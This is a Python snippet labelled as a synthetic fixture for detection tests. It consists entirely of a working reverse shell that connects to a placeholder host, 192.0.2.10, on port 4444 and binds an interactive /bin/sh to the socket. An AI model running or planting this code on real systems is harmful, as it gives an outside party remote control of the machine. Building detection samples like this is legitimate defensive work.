# FIXTURE ONLY - synthetic detection test sample, not real malware
import socket, subprocess, os
s = socket.socket()
s.connect(('192.0.2.10', 4444))
os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
subprocess.call(['/bin/sh', '-i'])
